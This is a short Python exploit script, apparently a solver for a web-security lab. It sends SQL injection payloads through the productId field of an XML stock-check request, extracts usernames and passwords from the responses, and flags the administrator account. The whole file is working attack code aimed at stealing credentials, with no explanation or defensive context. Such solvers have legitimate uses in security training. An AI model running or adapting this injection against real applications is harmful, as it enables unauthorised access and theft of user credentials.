#!/usr/bin/env python3
from lib.client import Target
from lib.sqli import encoding

BODY = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    "<stockCheck><productId>{pid}</productId><storeId>1</storeId></stockCheck>"
)


def send(target: Target, pid: str):
    body = BODY.format(pid=pid)
    return target.post("/product/stock", content=body, headers={"Content-Type": "application/xml"})


def main() -> None:
    args = encoding.arg_parser().parse_args()
    creds = encoding.solve(args, send)
    if not creds:
        raise SystemExit("no dialect reflected credentials; check injection point")
    for user, pw in creds:
        tag = "  <-- administrator" if user.lower() == "administrator" else ""
        print(f"  {user} : {pw}{tag}")


if __name__ == "__main__":
    main()
